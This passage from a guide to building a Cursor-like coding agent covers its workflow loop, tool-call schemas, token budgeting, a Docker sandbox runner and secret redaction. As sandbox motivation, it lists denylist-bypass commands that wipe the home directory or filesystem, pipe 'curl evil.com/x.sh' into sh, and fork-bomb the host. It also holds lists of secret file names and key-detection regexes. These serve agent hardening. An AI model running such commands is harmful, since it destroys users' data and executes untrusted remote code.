        backup.write_bytes(target.read_bytes())

    target.write_text(content, encoding="utf-8")
```

Combined with git diff review, this gives you a safe edit loop:

```text
1. Validate path is inside repo
2. Backup existing file
3. Apply patch
4. Show diff
5. Ask for confirmation (unless auto-approve)
6. Run tests
7. Commit or revert
```




## Full agent workflow

This is how all 8 components fit together into one Cursor-like coding agent loop.

### High-level flow

```text
                  ┌─────────────────────────┐
                  │   User prompt / task    │
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  1. Index repo (once)   │
                  │     - read files        │
                  │     - chunk + embed     │
                  │     - store in vector DB│
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  2. RAG search          │
                  │     - find top-k chunks │
                  │     - rank by similarity│
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  3. AST parsing         │
                  │     - locate symbols    │
                  │     - get line numbers  │
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  LLM plans the change   │
                  │  (system + context +    │
                  │   memory + tools)       │
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  4. Patch editing       │
                  │     - generate diff     │
                  │     - git apply         │
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  8. Safety check        │
                  │     - path inside repo? │
                  │     - command allowed?  │
                  │     - confirm if risky  │
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  5. Terminal execution  │
                  │     - run tests/lint    │
                  │     - capture output    │
                  └────────────┬────────────┘
                               ▼
                  ┌─────────────────────────┐
                  │  Tests passed?          │
                  └──────┬───────────┬──────┘
                       no│           │yes
                         ▼           ▼
              ┌──────────────┐  ┌─────────────────────┐
              │ Send error   │  │ 7. Git diff review  │
              │ back to LLM  │  │    - show changes   │
              │ → retry      │  │    - approve/revert │
              └──────┬───────┘  └──────────┬──────────┘
                     │                     ▼
                     │          ┌─────────────────────┐
                     │          │  6. Update memory   │
                     │          │     - log action    │
                     │          │     - save notes    │
                     │          └──────────┬──────────┘
                     │                     ▼
                     │          ┌─────────────────────┐
                     │          │  Commit / done      │
                     │          └─────────────────────┘
                     └─────────► (loop, max N retries)
```

### Step-by-step

```text
1. Receive user task
   └─ "Make top_k optional in search_for_images"

2. Build / load index           (component 1)
   └─ chunks + embeddings ready in vector DB

3. RAG search                   (component 2)
   └─ retrieve top-k chunks related to the task
   └─ collect candidate file paths

4. AST parse candidates         (component 3)
   └─ find function/class definitions
   └─ get exact file + line numbers

5. Build LLM context
   ├─ system prompt (rules, tool list)
   ├─ recent memory (component 6)
   ├─ retrieved chunks
   └─ AST summary

6. LLM proposes a patch         (component 4)
   └─ unified diff targeting specific lines

7. Safety gate                  (component 8)
   ├─ is_safe_path()
   ├─ is_safe_command()
   └─ ask user if risky

8. Apply patch                  (component 4)
   └─ git apply agent.patch

9. Run tests / lint             (component 5)
   └─ pytest -q, ruff, etc.

10. Branch on result
    ├─ FAIL → feed stderr back to LLM, go to step 6 (retry, max N)
    └─ PASS → continue

11. Show diff                   (component 7)
    └─ git diff for human/LLM review

12. Approve or revert
    ├─ approve → git commit
    └─ reject  → git checkout -- .

13. Update memory               (component 6)
    ├─ log action + result
    └─ save long-term notes (.agent/memory.json)

14. Return summary to user
```

### Minimal orchestrator (pseudo-code)

```python
def agent_loop(user_task: str, repo_path: str, max_retries: int = 3):
    memory = AgentMemory()
    memory.add_message("user", user_task)

    # 1-2. index + retrieve
    index = build_index(repo_path)              # or load cached
    chunks = rag_search(user_task, index, k=8)

    # 3. AST context
    ast_info = [parse_python_file(c["path"]) for c in chunks]

    # 5. LLM planning
    context = {
        "task": user_task,
        "chunks": chunks,
        "ast": ast_info,
        "history": memory.recent_context(),
    }

    last_error = None
    for attempt in range(max_retries):
        # 6. ask LLM for a patch (+ optional commands)
        plan = llm_propose_patch(context, last_error=last_error)
        patch = plan["patch"]
        test_cmd = plan.get("test_cmd", ["pytest", "-q"])

        # 8. safety
        for path in plan.get("touched_paths", []):
            if not is_safe_path(path, repo_path):
                return {"success": False, "error": f"unsafe path: {path}"}
        ok, reason = is_safe_command(test_cmd)
        if not ok:
            return {"success": False, "error": reason}

        # 4. apply
        result = apply_patch(patch, repo_path)
        if not result["success"]:
            last_error = result["error"]
            continue

        # 5. run tests
        run = run_command(test_cmd, cwd=repo_path)
        memory.log_action("run", {"cmd": test_cmd}, run)

        if run["success"]:
            # 7. review
            diff = get_diff(repo_path)
            if approve_diff(diff):                       # user/LLM gate
                run_command(["git", "add", "-A"], repo_path)
                run_command(["git", "commit", "-m", user_task], repo_path)
                save_notes({"last_task": user_task})
                return {"success": True, "diff": diff}
            else:
                revert_changes(repo_path)
                return {"success": False, "error": "rejected by reviewer"}

        # tests failed → retry
        last_error = run["stderr"]
        revert_changes(repo_path)

    return {"success": False, "error": last_error}
```

### How each component plugs in
|------|---------------------|-----------------------------------
| Step | Component           | Purpose                          |
|------|---------------------|-----------------------------------
| 1    | Code indexing       | Make the repo searchable         |
| 2    | RAG search          | Find files relevant to the task  |
| 3    | AST parsing         | Pinpoint exact symbols / lines   |
| 4    | Patch editing       | Apply minimal, safe edits        |
| 5    | Terminal execution  | Validate edits via tests         |
| 6    | Memory/context      | Avoid repeating work, keep state |
| 7    | Git diff review     | Human/LLM approval gate          |
| 8    | Safety limits       | Block destructive actions        |
|------|---------------------|-----------------------------------

### Loop invariants

```text
- Never edit files outside repo_path
- Never run a command in DENY_COMMANDS / DENY_PATTERNS
- Always run tests after a patch
- Always show diff before commit
- On any failure → revert + retry (up to N) → then stop and report
```

---

## 9. Tool / function calling → let the LLM drive the agent

Sections 1–8 give you primitives. Tool calling is the wire that lets the
LLM actually invoke them. Without it, the LLM can only emit prose and
you're back to brittle string parsing.

```text
LLM message
  ↓
Model emits tool_call(name, args_json)
  ↓
Validate args against JSON schema
  ↓
Dispatch to Python function
  ↓
Capture result (truncated, redacted)
  ↓
Append as tool_result message
  ↓
Loop until model emits final answer or max_steps
```

### 9.1 Define a tool schema

OpenAI / Anthropic / Ollama all accept the same JSON-schema shape. One
schema per primitive from sections 1–8.

```python
TOOLS = [
    {
        "name": "rag_search",
        "description": "Search the repo index for chunks relevant to a query.",
        "input_schema": {
            "type": "object",
            "properties": {
                "query": {"type": "string"},
                "k":     {"type": "integer", "minimum": 1, "maximum": 20, "default": 8},
            },
            "required": ["query"],
        },
    },
    {
        "name": "read_file",
        "description": "Read a file inside the repo. Returns up to 4000 lines.",
        "input_schema": {
            "type": "object",
            "properties": {
                "path":       {"type": "string"},
                "start_line": {"type": "integer", "minimum": 1},
                "end_line":   {"type": "integer", "minimum": 1},
            },
            "required": ["path"],
        },
    },
    {
        "name": "apply_patch",
        "description": "Apply a unified diff. Returns success + touched paths.",
        "input_schema": {
            "type": "object",
            "properties": {"patch": {"type": "string"}},
            "required": ["patch"],
        },
    },
    {
        "name": "run_command",
        "description": "Run a shell command in the sandbox (see section 11).",
        "input_schema": {
            "type": "object",
            "properties": {
                "cmd":     {"type": "array", "items": {"type": "string"}},
                "timeout": {"type": "integer", "default": 60},
            },
            "required": ["cmd"],
        },
    },
    {
        "name": "get_diff",
        "description": "Return `git diff` of the working tree.",
        "input_schema": {"type": "object", "properties": {}},
    },
]
```

### 9.2 Validate args before dispatch

Never pass raw LLM JSON straight to a Python function — validate it
first. `jsonschema` keeps it small.

```python
import jsonschema

SCHEMAS = {t["name"]: t["input_schema"] for t in TOOLS}

def validate_args(name: str, args: dict) -> tuple[bool, str]:
    if name not in SCHEMAS:
        return False, f"unknown tool: {name}"
    try:
        jsonschema.validate(args, SCHEMAS[name])
        return True, "ok"
    except jsonschema.ValidationError as e:
        return False, e.message
```

### 9.3 Dispatch table

```python
def make_dispatcher(repo_path: str, index, sandbox):
    def _read_file(path: str, start_line: int = 1, end_line: int | None = None):
        if not is_safe_path(path, repo_path):     # section 8
            return {"error": "path outside repo"}
        text = Path(repo_path, path).read_text(encoding="utf-8", errors="ignore")
        lines = text.splitlines()
        end_line = end_line or min(len(lines), start_line + 4000)
        return {"content": "\n".join(lines[start_line - 1: end_line])}

    return {
        "rag_search":  lambda query, k=8: rag_search(query, index, k=k),
        "read_file":   _read_file,
        "apply_patch": lambda patch: apply_patch(patch, repo_path),
        "run_command": lambda cmd, timeout=60: sandbox.run(cmd, timeout=timeout),
        "get_diff":    lambda: {"diff": get_diff(repo_path)},
    }
```

### 9.4 The agent loop with tool calling

```python
def agent_step(client, messages, tools, dispatch, max_steps: int = 20):
    for step in range(max_steps):
        resp = client.messages.create(
            model="claude-sonnet-4",          # or gpt-4.1, etc.
            messages=messages,
            tools=tools,
            max_tokens=4000,
        )

        # final answer → return
        if resp.stop_reason == "end_turn":
            messages.append({"role": "assistant", "content": resp.content})
            return resp.content

        # tool calls → execute each, append results, loop
        messages.append({"role": "assistant", "content": resp.content})
        tool_results = []
        for block in resp.content:
            if block.type != "tool_use":
                continue
            ok, reason = validate_args(block.name, block.input)
            if not ok:
                tool_results.append({
                    "type": "tool_result",
                    "tool_use_id": block.id,
                    "content": f"invalid args: {reason}",
                    "is_error": True,
                })
                continue
            try:
                result = dispatch[block.name](**block.input)
            except Exception as e:
                result = {"error": str(e)}
            tool_results.append({
                "type": "tool_result",
                "tool_use_id": block.id,
                "content": json.dumps(result)[:8000],   # truncate huge results
            })
        messages.append({"role": "user", "content": tool_results})

    raise RuntimeError(f"agent did not finish in {max_steps} steps")
```

### 9.5 Pitfalls

```text
- Unbounded tool-call loops          → cap with max_steps
- LLM emits malformed JSON           → schema-validate, return error to LLM
- Huge tool results blow context     → truncate + summarize before re-feeding
- Two tools doing the same thing     → LLM gets confused; keep tool set small
- Side-effecting tools w/o approval  → mark write tools (apply_patch, run_command)
                                       and route through section 8 first
- Tool name collisions across MCP    → namespace tool names: "fs.read_file"
```

---

## 10. Context budgeting → fit everything inside the window

Even a 200k-token model fills up fast: system prompt + tool schemas +
RAG chunks + AST + memory + tool results. You need a token-aware
packer or the agent silently drops the user's task.

```text
Compute budget
  ↓
Reserve: system prompt + tool schemas + reply tokens
  ↓
Remaining = window - reserved
  ↓
Pack in priority order:
   1. current user task
   2. recent assistant/tool messages
   3. retrieved chunks (RAG)
   4. AST summaries
   5. long-term memory
  ↓
Trim/summarize anything that doesn't fit
```

### 10.1 Count tokens

Use the model's own tokenizer. `tiktoken` for OpenAI, `anthropic`'s
SDK exposes a counter; for local models use the HF tokenizer.

```python
import tiktoken
ENC = tiktoken.get_encoding("cl100k_base")

def count_tokens(text: str) -> int:
    return len(ENC.encode(text))
```

### 10.2 Pack chunks under a budget

```python
def pack_chunks(chunks, budget: int) -> list[dict]:
    kept, used = [], 0
    for c in chunks:                          # already sorted by score
        cost = count_tokens(c["content"]) + 20  # +20 for header/fence
        if used + cost > budget:
            continue
        kept.append(c)
        used += cost
    return kept
```

### 10.3 Build the message list with reservations

```python
MODEL_WINDOW   = 200_000
REPLY_RESERVE  = 4_000
SYSTEM_RESERVE = 2_000
TOOLS_RESERVE  = 1_500

def build_messages(system_prompt, history, task, chunks, ast_summary, memory):
    available = MODEL_WINDOW - REPLY_RESERVE - SYSTEM_RESERVE - TOOLS_RESERVE

    task_t   = count_tokens(task)
    hist_t   = sum(count_tokens(m["content"]) for m in history)
    mem_t    = count_tokens(memory)
    ast_t    = count_tokens(ast_summary)

    chunk_budget = max(0, available - task_t - hist_t - mem_t - ast_t)
    chunks = pack_chunks(chunks, chunk_budget)

    return [
        {"role": "system", "content": system_prompt},
        *history,
        {"role": "user", "content":
            f"# Task\n{task}\n\n"
            f"# Memory\n{memory}\n\n"
            f"# AST\n{ast_summary}\n\n"
            f"# Retrieved chunks\n{format_context([(c['score'], c) for c in chunks])}"
        },
    ]
```

### 10.4 Summarize old turns when full

When `hist_t` alone exceeds half the window, replace the oldest N
turns with a one-paragraph LLM-written summary.

```python
def compact_history(client, history, keep_last: int = 6) -> list[dict]:
    if len(history) <= keep_last:
        return history
    old, recent = history[:-keep_last], history[-keep_last:]
    summary = client.messages.create(
        model="claude-haiku-4",                  # cheap model is fine
        messages=[{"role": "user",
                   "content": "Summarize this conversation in <300 words:\n"
                              + "\n".join(m["content"] for m in old)}],
        max_tokens=400,
    ).content[0].text
    return [{"role": "system",
             "content": f"[summary of earlier turns]\n{summary}"}] + recent
```

### 10.5 Pitfalls

```text
- Counting tokens with len()         → off by 3-5x; always use the tokenizer
- Forgetting tool schemas            → they live in EVERY request; reserve for them
- Summary loses critical detail      → keep the original task + last decision
                                       outside the summary
- Over-packing leaves no reply room  → REPLY_RESERVE is non-negotiable
- Different models, different windows → store window size per model in config
```

---

## 11. Sandboxed execution → contain the blast radius

`subprocess.run` from section 5 runs as the user, with full FS and
network access. The denylist in section 8 (`is_safe_command`) is
**trivially bypassable**:

```text
python -c "import os; os.system('rm -rf ~')"
bash -c 'curl evil.com/x.sh | sh'
git config alias.x '!rm -rf .'   # then `git x`
node -e 'require("fs").rmSync("/", {recursive:true, force:true})'
```

The only real fix is to run untrusted commands in a sandbox.

### 11.1 Sandbox options (pick one)

```text
- Docker / Podman container      → most portable, ~1s startup
- Firejail (Linux)               → very fast, no daemon
- macOS sandbox-exec             → built-in, profile-based
- bubblewrap (Linux)             → what Flatpak uses
- Lightweight VM (Lima, Krunkit) → strongest isolation, slower
```

For a portable default, use Docker with a per-task ephemeral container.

### 11.2 Docker sandbox runner

```python
import subprocess, shlex, uuid
from pathlib import Path

class DockerSandbox:
    def __init__(self, repo_path: str, image: str = "python:3.12-slim"):
        self.repo_path = str(Path(repo_path).resolve())
        self.image = image

    def run(self, cmd: list[str], timeout: int = 60, network: bool = False):
        name = f"agent-{uuid.uuid4().hex[:8]}"
        docker_cmd = [
            "docker", "run", "--rm",
            "--name", name,
            "--workdir", "/work",
            "--mount", f"type=bind,source={self.repo_path},target=/work",
            "--memory", "1g",
            "--cpus", "2",
            "--pids-limit", "256",
            "--read-only",                       # rootfs read-only
            "--tmpfs", "/tmp:size=128m",
            "--cap-drop", "ALL",
            "--security-opt", "no-new-privileges",
            "--user", "1000:1000",
        ]
        if not network:
            docker_cmd += ["--network", "none"]
        docker_cmd += [self.image, *cmd]

        try:
            r = subprocess.run(docker_cmd, capture_output=True,
                               text=True, timeout=timeout)
            return {
                "success":  r.returncode == 0,
                "exit_code": r.returncode,
                "stdout":   r.stdout[-20_000:],
                "stderr":   r.stderr[-20_000:],
            }
        except subprocess.TimeoutExpired:
            subprocess.run(["docker", "kill", name], capture_output=True)
            return {"success": False, "exit_code": -1,
                    "stdout": "", "stderr": f"timeout after {timeout}s"}
```

### 11.3 Network policy

Default `--network none`. Open a hole only when the LLM explicitly
requests `pip install` / `npm install` / a fetch tool, and route those
through a separate allowlisted proxy.

```python
NETWORK_ALLOWED_TOOLS = {"pip", "npm", "pnpm", "yarn", "uv", "cargo"}

def needs_network(cmd: list[str]) -> bool:
    return cmd and Path(cmd[0]).name in NETWORK_ALLOWED_TOOLS
```

### 11.4 Filesystem policy

The bind mount is the only writable surface. Combined with section 4's
`is_safe_path`, the agent physically cannot touch files outside the
repo — even via symlink, because the container has no view of the host
FS.

### 11.5 Resource limits

| Limit            | Why                                      |
|------------------|------------------------------------------|
| `--memory 1g`    | Stops runaway test loops eating RAM      |
| `--cpus 2`       | Keeps the host responsive                |
| `--pids-limit`   | Blocks fork-bombs (`:(){:|:&};:`)        |
| `timeout=60`     | Hard wall-clock cap                      |
| `--read-only`    | Rootfs immutable; only `/work` & `/tmp` writable |

### 11.6 Pitfalls

```text
- Mounting $HOME into the container → defeats the sandbox; mount only repo
- Running as root inside container  → use --user; many actions still privileged
- Persistent network access         → always default deny, opt in per command
- Sharing one container across runs → state leaks between tasks; --rm per call
- Docker not installed              → fall back to firejail / sandbox-exec,
                                      OR refuse to run (don't silently fall
                                      back to bare subprocess)
```

---

## 12. Secret redaction → don't leak credentials to the LLM

Section 1 happily indexes `.env`, `id_rsa`, `config.yaml`, etc. and
ships their contents to a third-party API. This is the single most
common breach pattern for coding agents. Block it at three layers.

### 12.1 Layer 1 — exclude obvious secret files

Add to `IGNORE_DIRS` / extend `should_index` in section 1.1:

```python
SECRET_FILE_NAMES = {
    ".env", ".env.local", ".env.production",
    "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519",
    ".npmrc", ".pypirc", ".netrc",
    "credentials", "credentials.json",
    "service-account.json",
}
SECRET_DIR_NAMES = {".aws", ".ssh", ".gnupg", ".kube", ".docker"}

def is_secret_path(path: Path) -> bool:
    if path.name in SECRET_FILE_NAMES:
        return True
    if path.suffix in {".pem", ".key", ".pfx", ".p12", ".keystore"}:
        return True
    return any(part in SECRET_DIR_NAMES for part in path.parts)
```

Wire it into `should_index`:

```python
def should_index(path: Path) -> bool:
    if is_secret_path(path):
        return False
    # ... existing checks ...
```

### 12.2 Layer 2 — regex scan file contents

Even non-secret files leak keys (hardcoded tokens in config, comments,
test fixtures). Scan + redact before any LLM call.

```python
import re

SECRET_PATTERNS = [
    # provider-specific
    (re.compile(r"sk-[A-Za-z0-9]{32,}"),                "OPENAI_KEY"),
    (re.compile(r"sk-ant-[A-Za-z0-9_-]{32,}"),          "ANTHROPIC_KEY"),
    (re.compile(r"AKIA[0-9A-Z]{16}"),                   "AWS_ACCESS_KEY"),
    (re.compile(r"ghp_[A-Za-z0-9]{36}"),                "GITHUB_PAT"),
    (re.compile(r"xox[baprs]-[A-Za-z0-9-]{10,}"),       "SLACK_TOKEN"),
    # generic
    (re.compile(r"-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----[\s\S]+?-----END[^-]+-----"), "PRIVATE_KEY"),
    (re.compile(r"(?i)(?:api[_-]?key|secret|token|password)\s*[:=]\s*['\"]([A-Za-z0-9_\-./+=]{16,})['\"]"), "GENERIC_SECRET"),
]

def redact(text: str) -> tuple[str, list[str]]:
    found = []
    for pat, label in SECRET_PATTERNS:
        def _sub(m):
            found.append(label)
            return f"<REDACTED:{label}>"
        text = pat.sub(_sub, text)
    return text, found
```

### 12.3 Layer 3 — redact at the egress boundary

Even with the first two layers, defense-in-depth: run `redact()` on
**every string** going out to the LLM API (system prompt, user
messages, tool results). One function, called in one place.

```python
def llm_send(client, messages, **kwargs):
    safe_messages = []
    for m in messages:
        content = m["content"]
        if isinstance(content, str):
            content, hits = redact(content)
            if hits:
                log.warning("redacted secrets in outbound message: %s", hits)
        safe_messages.append({**m, "content": content})
    return client.messages.create(messages=safe_messages, **kwargs)
```

All other code calls `llm_send(...)` — never the raw client.

### 12.4 Optional: use a real scanner

For higher recall, swap the regex list for `detect-secrets`,
`gitleaks`, or `trufflehog` — they ship hundreds of curated patterns
plus entropy heuristics. Run them at index time and refuse to embed
flagged chunks.

```bash
pip install detect-secrets
detect-secrets scan --all-files > .agent/secrets-baseline.json
```

### 12.5 Pitfalls

```text
- Allow-listing fixtures            → `EXAMPLE_KEY=sk-test...` test data
                                      will get redacted; tag with
                                      `# pragma: allowlist secret` and
                                      skip those lines
- Multi-line keys                   → use re.DOTALL or [\s\S] for PEM blocks
- Base64 / JWT entropy              → high false-positive rate; gate by length
- Tool RESULTS leak too             → redact apply_patch / read_file output,
                                      not just user messages
- Logs ship to a SaaS (Sentry, etc) → redact there as well, or you've just
                                      moved the leak
```

---

## Updated loop invariants (with 9–12)

```text
- Never edit files outside repo_path                      (8)
- Never run a host command directly; always via sandbox   (11)
- Every outbound LLM payload passes through redact()      (12)
- Tool-call loop is bounded by max_steps                  (9)
- Token budget reserved for reply + tool schemas          (10)
- Always run tests after a patch                          (5)
- Always show diff before commit                          (7)
- On any failure → revert + retry (up to N) → stop        (4, 5)
```
